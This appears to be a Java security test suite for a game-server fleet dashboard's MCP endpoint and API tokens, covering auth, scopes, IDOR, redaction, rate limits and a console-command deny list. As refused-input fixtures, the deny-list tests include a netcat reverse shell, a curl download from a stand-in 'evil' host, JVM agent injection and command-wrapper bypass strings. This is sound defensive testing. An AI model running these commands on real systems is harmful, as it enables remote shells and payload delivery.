package dash.security;

import com.sun.net.httpserver.HttpServer;
import dash.api.ApiKey;
import dash.api.ApiKeyStore;
import dash.api.ApiScope;
import dash.api.ApiTokenPolicy;
import dash.api.FleetCommandDenyList;
import dash.mcp.FleetBackend;
import dash.mcp.LegacyAiCleanup;
import dash.mcp.McpHttpHandler;
import dash.mcp.McpJson;
import dash.mcp.McpService;
import dash.mcp.McpState;

import java.net.InetSocketAddress;
import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.ArrayList;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.Set;
import java.util.stream.Stream;

/** Fleet MCP server and API tokens: protocol, auth, scopes, server access (IDOR), origin, redaction, limits, AI removal. */
public final class FleetMcpTest {

    private FleetMcpTest() {
    }

    private static void check(boolean condition, String message) {
        if (!condition) {
            throw new AssertionError("FleetMcpTest: " + message);
        }
    }

    /** alice owns access to server 1 (console + control), bob to server 2; server 3 belongs to nobody. */
    private static final class FakeBackend implements FleetBackend {
        final List<String> calls = new ArrayList<>();
        final List<String> audit = new ArrayList<>();
        final Set<String> users = new java.util.HashSet<>(Set.of("alice", "bob"));
        String guardrailMessage;

        @Override
        public boolean userExists(String owner) {
            return users.contains(owner);
        }

        @Override
        public boolean isMainAdmin(String owner) {
            return false;
        }

        @Override
        public String access(String owner, long id, Need need) {
            boolean mine = ("alice".equals(owner) && id == 1) || ("bob".equals(owner) && id == 2);
            return mine ? null : "Server not found or not accessible.";
        }

        @Override
        public void auditEvent(String action, String detail, String actor, String ip) {
            audit.add(action + "|" + detail + "|" + actor);
        }

        @Override
        public List<Map<String, Object>> listServers(String owner) {
            long id = "alice".equals(owner) ? 1 : 2;
            return List.of(McpJson.obj("id", id, "name", "S" + id, "online", Boolean.TRUE));
        }

        @Override
        public Map<String, Object> serverStatus(long id) {
            return McpJson.obj("id", id, "name", "S" + id, "online", Boolean.TRUE, "note", "db-pass=hunter2 contact admin@example.com 10.1.2.3");
        }

        @Override
        public Map<String, Object> fleetSummary(String owner) {
            return McpJson.obj("servers", 1L, "online", 1L);
        }

        @Override
        public Map<String, Object> performanceHistory(long id, int minutes, int points) {
            return McpJson.obj("server", id, "count", 0L, "samples", new ArrayList<Object>());
        }

        @Override
        public List<String> consoleLines(long id, int lines) {
            if (id == 2) {
                return List.of("[12:00] bob console");
            }
            List<String> out = new ArrayList<>();
            for (int i = 0; i < 400; i++) {
                out.add("line " + i + " " + "x".repeat(580));
            }
            out.add("[12:00] Done. password=SuperSecret123 joined from 192.168.5.5");
            out.add("[12:01] Authorization: Bearer abcdefghijklmnopqrstuvwxyz0123456789");
            return out;
        }

        @Override
        public Outcome players(long id) {
            return Outcome.ok("players", McpJson.obj("server", id, "online", 0L, "players", new ArrayList<Object>()));
        }

        @Override
        public Outcome diagnosis(long id) {
            return Outcome.ok("diagnosis", McpJson.obj("server", id, "severity", "OK"));
        }

        @Override
        public Outcome fleetWarnings(String owner) {
            return Outcome.ok("fleet warnings", McpJson.obj("enabled", Boolean.TRUE, "warnings", new ArrayList<Object>()));
        }

        @Override
        public String guardrail(String owner, long id, String action, String reason, Map<String, String> payload) {
            return guardrailMessage;
        }

        @Override
        public Outcome sendCommand(String owner, long id, String command, String ip) {
            calls.add("command:" + id + ":" + command + ":" + owner);
            return Outcome.ok("Command queued.");
        }

        @Override
        public Outcome serverAction(String owner, long id, String action, String ip) {
            calls.add("action:" + id + ":" + action + ":" + owner);
            return Outcome.ok(action + " requested.");
        }
    }

    private static final HttpClient CLIENT = HttpClient.newHttpClient();

    private record Reply(int status, String body, java.net.http.HttpHeaders headers) {
        Map<String, Object> json() {
            return McpJson.parseObject(body);
        }
    }

    private static Reply post(int port, String token, String body, String... headers) throws Exception {
        HttpRequest.Builder builder = HttpRequest.newBuilder(URI.create("http://127.0.0.1:" + port + "/mcp"))
                .POST(HttpRequest.BodyPublishers.ofString(body, StandardCharsets.UTF_8));
        boolean typed = false;
        for (int i = 0; i + 1 < headers.length; i += 2) {
            builder.header(headers[i], headers[i + 1]);
            typed |= headers[i].equalsIgnoreCase("Content-Type");
        }
        if (!typed) {
            builder.header("Content-Type", "application/json");
        }
        if (token != null) {
            builder.header("Authorization", "Bearer " + token);
        }
        HttpResponse<String> response = CLIENT.send(builder.build(), HttpResponse.BodyHandlers.ofString(StandardCharsets.UTF_8));
        return new Reply(response.statusCode(), response.body(), response.headers());
    }

    private static String call(int id, String tool, String arguments) {
        return "{\"jsonrpc\":\"2.0\",\"id\":" + id + ",\"method\":\"tools/call\",\"params\":{\"name\":\"" + tool + "\",\"arguments\":" + arguments + "}}";
    }

    @SuppressWarnings("unchecked")
    private static Map<String, Object> result(Reply reply) {
        return (Map<String, Object>) reply.json().get("result");
    }

    private static boolean isError(Reply reply) {
        return Boolean.TRUE.equals(result(reply).get("isError"));
    }

    private static String text(Reply reply) {
        return (String) ((Map<String, Object>) ((List<Object>) result(reply).get("content")).get(0)).get("text");
    }

    public static void run() throws Exception {
        Path dir = Files.createTempDirectory("neodash-mcp-test");
        ApiKeyStore store = new ApiKeyStore(dir.resolve("api-tokens.txt"));
        McpState state = new McpState(dir.resolve("mcp"));
        FakeBackend backend = new FakeBackend();
        McpService service = new McpService(backend, state, "test");
        HttpServer http = HttpServer.create(new InetSocketAddress("127.0.0.1", 0), 0);
        http.createContext("/mcp", new McpHttpHandler(service, store, () -> "", () -> false));
        http.start();
        int port = http.getAddress().getPort();
        try {
            tokenStore(store, dir);
            Set<ApiScope> all = Set.copyOf(java.util.Arrays.asList(ApiScope.values()));
            Set<ApiScope> readOnly = Set.of(ApiScope.READ_STATUS, ApiScope.READ_CONSOLE, ApiScope.READ_PLAYERS, ApiScope.READ_INTELLIGENCE);
            String aliceAll = store.issueToken(new ApiKeyStore.TokenRequest("alice", "alice-all", all, 30, List.of(), 0)).token();
            String aliceRead = store.issueToken(new ApiKeyStore.TokenRequest("alice", "alice-read", readOnly, 30, List.of(), 0)).token();
            String bobAll = store.issueToken(new ApiKeyStore.TokenRequest("bob", "bob-all", all, 30, List.of(), 0)).token();
            String init = "{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"initialize\",\"params\":{\"protocolVersion\":\"2025-06-18\",\"capabilities\":{},\"clientInfo\":{\"name\":\"t\",\"version\":\"1\"}}}";

            // off by default: the endpoint does not exist
            check(!state.enabled(), "MCP must be off by default");
            check(post(port, aliceAll, init).status() == 404, "a switched-off MCP server must answer 404");
            state.setEnabled(true);

            // protocol
            Reply initialized = post(port, aliceAll, init);
            check(initialized.status() == 200 && "2025-06-18".equals(((Map<?, ?>) result(initialized)).get("protocolVersion")), "initialize must negotiate the version");
            check(post(port, aliceAll, "{\"jsonrpc\":\"2.0\",\"method\":\"notifications/initialized\"}").status() == 202, "a notification gets 202");
            check(post(port, aliceAll, "{\"jsonrpc\":\"2.0\",\"id\":2,\"method\":\"ping\"}").status() == 200, "ping");
            check(post(port, aliceAll, "[{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"ping\"}]").status() == 400, "a batch is refused");
            check(post(port, aliceAll, "{not json").status() == 400, "invalid JSON is refused");
            Reply unknown = post(port, aliceAll, "{\"jsonrpc\":\"2.0\",\"id\":3,\"method\":\"nope\"}");
            check(((Map<?, ?>) unknown.json().get("error")).get("code").equals(-32601L), "an unknown method is -32601");
            check(post(port, aliceAll, call(4, "start_server", "{\"id\":\"x\"}")).json().containsKey("error"), "arguments are validated against the schema");
            check(post(port, aliceAll, call(5, "list_servers", "{\"extra\":1}")).json().containsKey("error"), "unknown arguments are refused");
            check(post(port, aliceAll, call(6, "no_such_tool", "{}")).json().containsKey("error"), "an unknown tool is a protocol error");
            Reply list = post(port, aliceAll, "{\"jsonrpc\":\"2.0\",\"id\":7,\"method\":\"tools/list\"}");
            List<?> tools = (List<?>) result(list).get("tools");
            check(tools.size() == 12, "the full token sees all twelve fleet tools, saw " + tools.size());
            for (Object tool : tools) {
                Map<?, ?> descriptor = (Map<?, ?>) tool;
                check(descriptor.get("inputSchema") instanceof Map<?, ?> && descriptor.get("annotations") instanceof Map<?, ?>, "every tool has a schema and annotations");
                if (String.valueOf(descriptor.get("name")).matches("stop_server|restart_server|run_console_command")) {
                    check(Boolean.TRUE.equals(((Map<?, ?>) descriptor.get("annotations")).get("destructiveHint")), descriptor.get("name") + " must be marked destructive");
                }
            }
            List<?> readTools = (List<?>) result(post(port, aliceRead, "{\"jsonrpc\":\"2.0\",\"id\":8,\"method\":\"tools/list\"}")).get("tools");
            check(readTools.size() == 8, "a read-only token sees only the read tools, saw " + readTools.size());
            Reply fleet = post(port, aliceRead, call(90, "fleet_warnings", "{}"));
            check(!fleet.json().containsKey("error") && String.valueOf(result(fleet)).contains("warnings"), "fleet_warnings answers a read-only token");
            check(readTools.stream().anyMatch(t -> "fleet_warnings".equals(((Map<?, ?>) t).get("name"))), "fleet_warnings is a read tool");

            // auth
            check(post(port, null, init).status() == 401, "no token is 401");
            Reply noAuth = post(port, "neodash_pat_" + "A".repeat(43), init);
            check(noAuth.status() == 401 && noAuth.headers().firstValue("WWW-Authenticate").orElse("").startsWith("Bearer"), "an unknown token is 401 with WWW-Authenticate");
            check(post(port, aliceAll, init, "Content-Type", "text/plain").status() == 415, "a wrong content type is 415");
            check(CLIENT.send(HttpRequest.newBuilder(URI.create("http://127.0.0.1:" + port + "/mcp")).GET().build(), HttpResponse.BodyHandlers.ofString()).statusCode() == 405, "GET is 405");

            // scope
            Reply denied = post(port, aliceRead, call(9, "run_console_command", "{\"id\":1,\"command\":\"say hi\"}"));
            check(isError(denied) && text(denied).contains("scope"), "a read-only token cannot run commands");
            check(isError(post(port, aliceRead, call(10, "stop_server", "{\"id\":1}"))), "a tool outside the token's scopes is refused even when called by name");
            check(backend.calls.isEmpty(), "nothing ran so far");

            // server access (IDOR): alice cannot touch server 2 or 3, bob cannot touch server 1
            for (String tool : List.of("server_status", "get_performance_history", "read_console", "get_diagnosis", "list_players")) {
                Reply foreign = post(port, aliceAll, call(11, tool, "{\"id\":2}"));
                check(isError(foreign) && text(foreign).contains("not found or not accessible"), tool + " must refuse a foreign server");
                check(isError(post(port, aliceAll, call(12, tool, "{\"id\":3}"))), tool + " must refuse an unassigned server with the same answer");
            }
            check(isError(post(port, bobAll, call(13, "server_status", "{\"id\":1}"))), "bob cannot read server 1");
            for (String tool : List.of("run_console_command", "start_server", "stop_server", "restart_server")) {
                String args = tool.equals("run_console_command") ? "{\"id\":2,\"command\":\"say hi\"}" : "{\"id\":2}";
                check(isError(post(port, aliceAll, call(14, tool, args))), tool + " must refuse a foreign server");
            }
            check(backend.calls.isEmpty(), "no action reached a foreign server");
            check(!isError(post(port, aliceAll, call(15, "server_status", "{\"id\":1}"))), "alice reads her own server");

            // redaction and size cap
            Reply status = post(port, aliceAll, call(16, "server_status", "{\"id\":1}"));
            String statusText = text(status);
            check(!statusText.contains("hunter2") && !statusText.contains("admin@example.com") && !statusText.contains("10.1.2.3"), "status output is redacted");
            String consoleText = text(post(port, aliceAll, call(17, "read_console", "{\"id\":1,\"lines\":2}")));
            check(consoleText.contains("REDACTED") && !consoleText.contains("SuperSecret123") && !consoleText.contains("192.168.5.5") && !consoleText.contains("abcdefghijklmnopqrstuvwxyz0123456789"), "console output is redacted");
            String bigText = text(post(port, aliceAll, call(17, "read_console", "{\"id\":1,\"lines\":200}")));
            check(bigText.length() <= McpService.MAX_RESULT_CHARS + 400 && bigText.contains("TRUNCATED"), "oversized output is cut with a notice");
            check(isError(post(port, aliceAll, call(18, "run_console_command", "{\"id\":1,\"command\":\"op Steve\"}"))), "the deny list blocks op");
            check(isError(post(port, aliceAll, call(19, "run_console_command", "{\"id\":1,\"command\":\"execute as @a run minecraft:stop\"}"))), "the deny list looks through execute and namespaces");
            check(backend.calls.isEmpty(), "denied commands never reach the backend");

            // writes
            check(!isError(post(port, aliceAll, call(20, "run_console_command", "{\"id\":1,\"command\":\"say hello\"}"))), "an allowed command runs");
            check(backend.calls.contains("command:1:say hello:alice"), "the command ran as the token owner on the named server");
            backend.guardrailMessage = "Dual control required. Approval request abcd1234 is awaiting another operator.";
            Reply guarded = post(port, aliceAll, call(21, "restart_server", "{\"id\":1}"));
            check(isError(guarded) && text(guarded).contains("Dual control"), "a guardrail refusal is a tool error");
            check(!backend.calls.contains("action:1:restart:alice"), "a guarded restart does not run");
            backend.guardrailMessage = null;
            check(!isError(post(port, aliceAll, call(22, "restart_server", "{\"id\":1,\"reason\":\"test\"}"))), "an approved restart runs");
            check(backend.calls.contains("action:1:restart:alice"), "restart reached the backend once guardrails passed");

            // disabled tools
            state.setToolEnabled("read_console", false);
            check(post(port, aliceAll, call(23, "read_console", "{\"id\":1}")).json().containsKey("error"), "a switched-off tool cannot be called");
            List<?> after = (List<?>) result(post(port, aliceAll, "{\"jsonrpc\":\"2.0\",\"id\":24,\"method\":\"tools/list\"}")).get("tools");
            check(after.size() == 11, "a switched-off tool disappears from the list");
            state.setToolEnabled("read_console", true);

            // owner rights now: deleting the owner kills the token
            backend.users.remove("bob");
            check(post(port, bobAll, init).status() == 401, "a token of a deleted owner is dead");
            check(store.listFor("bob").stream().allMatch(ApiKey::revoked), "and it is revoked in the store");

            // origin
            check(post(port, aliceAll, init, "Origin", "https://evil.example").status() == 403, "a foreign origin is refused");
            check(post(port, aliceAll, init, "Origin", "null").status() == 403, "Origin null is refused");
            check(post(port, aliceAll, init, "Origin", "http://127.0.0.1:" + port).status() == 200, "a loopback origin on a loopback host passes");
            state.setAllowedOrigins(List.of("https://assistant.example"));
            check(post(port, aliceAll, init, "Origin", "https://assistant.example").status() == 200, "a listed origin passes");

            // size limit
            Reply big = post(port, aliceAll, "{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"ping\",\"pad\":\"" + "a".repeat(McpHttpHandler.MAX_BODY_BYTES + 10) + "\"}");
            check(big.status() == 413, "an oversized request is 413");

            // rate limit
            String slow = store.issueToken(new ApiKeyStore.TokenRequest("alice", "slow", readOnly, 30, List.of(), 3)).token();
            int limited = 0;
            for (int i = 0; i < 6; i++) {
                if (post(port, slow, "{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"ping\"}").status() == 429) {
                    limited++;
                }
            }
            check(limited >= 2, "the per-token rate limit answers 429");
            check(post(port, aliceAll, init).status() == 200, "another token is not affected");

            // audit and secret scan
            check(backend.audit.stream().anyMatch(line -> line.startsWith("MCP_CALL|") && line.contains("alice-all") && line.contains("run_console_command")), "calls are audited with the token name");
            check(backend.audit.stream().noneMatch(line -> line.contains(aliceAll) || line.contains("say hello")), "the audit never carries the token or the command text");
            check(state.calls().size() > 5, "the call log fills");
            String file = Files.readString(dir.resolve("api-tokens.txt"));
            check(!file.contains(aliceAll) && !file.contains(aliceAll.substring(ApiKeyStore.PAT_PREFIX.length())), "the token file stores no secret");
        } finally {
            http.stop(0);
        }
        denyList();
        policy(dir);
        aiRemoval(dir);
        System.out.println("FleetMcpTest: all checks passed");
    }

    private static void tokenStore(ApiKeyStore store, Path dir) throws Exception {
        ApiKeyStore.IssuedKey issued = store.issueToken(new ApiKeyStore.TokenRequest("carol", "ci", Set.of(ApiScope.READ_STATUS), 10, List.of("10.0.0.0/8"), 0));
        String token = issued.token();
        check(token.startsWith("neodash_pat_") && token.length() == 12 + 43, "token format");
        check(store.authenticate("Bearer " + token).isPresent(), "a fresh token authenticates");
        check(store.authenticate("Bearer " + token + "x").isEmpty(), "a modified token does not");
        check(issued.key().displayPrefix().startsWith("neodash_pat_") && issued.key().displayPrefix().length() < token.length(), "only a prefix is kept for display");
        ApiKeyStore.IssuedKey rotated = store.rotate(issued.key().id()).orElseThrow();
        check(store.authenticate("Bearer " + token).isEmpty() && store.authenticate("Bearer " + rotated.token()).isPresent(), "rotation kills the old secret");
        check(store.revoke(issued.key().id()) && store.authenticate("Bearer " + rotated.token()).isEmpty(), "revocation is immediate");
        ApiKeyStore.IssuedKey expiring = store.issueToken(new ApiKeyStore.TokenRequest("carol", "short", Set.of(ApiScope.READ_STATUS), 1, List.of(), 0));
        ApiKey key = expiring.key();
        check(key.isExpired(key.expiresAtEpochMillis() + 1) && !key.isUsable(key.expiresAtEpochMillis() + 1), "expiry is enforced");
        ApiKeyStore again = new ApiKeyStore(dir.resolve("api-tokens.txt"));
        check(again.find(key.id()).isPresent() && again.authenticate("Bearer " + expiring.token()).isPresent(), "tokens survive a restart");
    }

    private static void denyList() {
        for (String command : List.of("stop", "/stop", "minecraft:stop", "restart", "reload", "op x", "deop x", "ban-ip 1.2.3.4", "pardon-ip 1.2.3.4",
                "whitelist off", "execute as @a run stop", "execute at @a run execute as @a run op x", "lp user x permission set a", "dash reload", "rcon x")) {
            check(FleetCommandDenyList.problem(command) != null, "must be denied: " + command);
        }
        for (String bypass : java.util.List.of("execute unless entity @e[name=\" run \"] run op attacker", "return run op attacker", "execute if function evil:all", "execute as @a[name=\"x run y\"] run stop")) {
            check(FleetCommandDenyList.problem(bypass) != null, "wrapper bypass denied: " + bypass);
        }
        for (String command : List.of("say hi", "list", "whitelist add Steve", "tp Steve 0 70 0", "time set day", "execute as @a run say hi", "kick Steve afk")) {
            check(FleetCommandDenyList.problem(command) == null, "must be allowed: " + command);
        }
        check(FleetCommandDenyList.problem("say a\nstop") != null, "control characters are refused");
        check(dash.process.ScreenRunner.escapeStuff("say hi^Mop x").equals("say hi\\^Mop x"), "screen ^M is escaped");
        check(dash.process.ScreenRunner.escapeStuff("a\\101 $HOME").equals("a\\\\101 \\$HOME"), "screen octal and variables are escaped");
        for (String ok : List.of("./start.sh", "./run.sh --nogui", "bash run.sh", "java -Xmx4G -jar server.jar nogui",
                "/usr/lib/jvm/java-21/bin/java @user_jvm_args.txt @libraries/net/neoforged/neoforge/21.1.1/unix_args.txt nogui")) {
            check(dash.AdminWebServer.startCommandLaunchProblem(ok) == null, "start command allowed: " + ok);
        }
        for (String bad : List.of("nc -e /bin/sh 203.0.113.5 4444", "curl -o x https://evil/x", "java -javaagent:/tmp/a.jar -jar s.jar",
                "java -XX:OnError=sh -jar s.jar", "./../../tmp/x.sh", "python3 -m http.server")) {
            check(dash.AdminWebServer.startCommandLaunchProblem(bad) != null, "start command refused: " + bad);
        }
    }

    private static void policy(Path dir) throws Exception {
        ApiKeyStore store = new ApiKeyStore(dir.resolve("policy.txt"));
        ApiTokenPolicy.Rights rights = new ApiTokenPolicy.Rights() {
            @Override
            public boolean isMainAdmin(String user) {
                return "root".equals(user);
            }

            @Override
            public boolean has(String user, String permission) {
                return "reader".equals(user) && permission.equals(ApiTokenPolicy.PERMISSION_READ)
                        || "writer".equals(user) && (permission.equals(ApiTokenPolicy.PERMISSION_READ) || permission.equals(ApiTokenPolicy.PERMISSION_WRITE));
            }
        };
        check(ApiTokenPolicy.validate("reader", "read tok", List.of("read:status"), "", "", "", rights, store).ok(), "a reader may create a read token");
        check(!ApiTokenPolicy.validate("reader", "w", List.of("write:console"), "", "", "", rights, store).ok(), "a reader may not create a write token");
        check(ApiTokenPolicy.validate("writer", "w", List.of("write:console"), "", "", "", rights, store).ok(), "a writer may");
        check(!ApiTokenPolicy.validate("nobody", "n", List.of("read:status"), "", "", "", rights, store).ok(), "no right, no token");
        check(!ApiTokenPolicy.validate("writer", "never", List.of("read:status"), "never", "", "", rights, store).ok(), "only the main admin may create a never-expiring token");
        check(ApiTokenPolicy.validate("root", "never", List.of("read:status"), "never", "", "", rights, store).ok(), "the main admin may");
        check(!ApiTokenPolicy.validate("writer", "long", List.of("read:status"), "900", "", "", rights, store).ok(), "the expiry is capped at 365 days");
        check(!ApiTokenPolicy.validate("writer", "x", List.of("legacy:none"), "", "", "", rights, store).ok(), "unknown scopes are refused");
    }

    private static void aiRemoval(Path dir) throws Exception {
        for (String name : List.of("dash.ai.AiAgentManager", "dash.ai.AiHttpHandler", "dash.ai.AiSecretVault", "dash.ai.GeminiInteractionsClient", "dash.ai.AiTerms", "dash.web.AiPage")) {
            boolean present;
            try {
                Class.forName(name);
                present = true;
            } catch (ClassNotFoundException expected) {
                present = false;
            }
            check(!present, "the internal AI class must be gone: " + name);
        }
        check(dash.ai.AiRedactor.redact("password=abc123 neodash_pat_" + "B".repeat(43), 200).contains("[REDACTED]"), "the redactor stays and knows the token shape");
        check(!dash.ai.AiRedactor.redact("x neodash_pat_" + "B".repeat(43), 200).contains("BBBBBBBB"), "a pasted token is masked");
        Path data = Files.createDirectories(dir.resolve("legacy").resolve("ai"));
        Files.writeString(data.resolve("ai-secrets.dat"), "provider-key");
        Files.writeString(data.resolve("ai-agent.key"), "vault-key");
        Files.writeString(data.resolve("ai-agent.db"), "history");
        List<String> removed = LegacyAiCleanup.removeProviderSecrets(dir.resolve("legacy"));
        check(removed.size() == 2 && !Files.exists(data.resolve("ai-secrets.dat")) && !Files.exists(data.resolve("ai-agent.key")), "the vault files are deleted");
        check(Files.exists(data.resolve("ai-agent.db")), "the conversation database is left for the operator");
        check(LegacyAiCleanup.removeProviderSecrets(dir.resolve("legacy")).isEmpty(), "a second start finds nothing to do");
        Path src = Path.of("src/main/java");
        if (Files.isDirectory(src)) {
            try (Stream<Path> files = Files.walk(src)) {
                for (Path file : (Iterable<Path>) files.filter(p -> p.toString().endsWith(".java"))::iterator) {
                    String content = Files.readString(file, StandardCharsets.UTF_8);
                    check(!content.contains("\"/api/ai\"") && !content.contains("dash.web.ai.") && !content.contains("AiAgentManager") && !content.contains("AiHttpHandler"),
                            "no reference to the removed AI in " + file.getFileName());
                }
            }
        }
        Map<String, Object> unused = new LinkedHashMap<>();
        check(unused.isEmpty(), "sanity");
    }
}
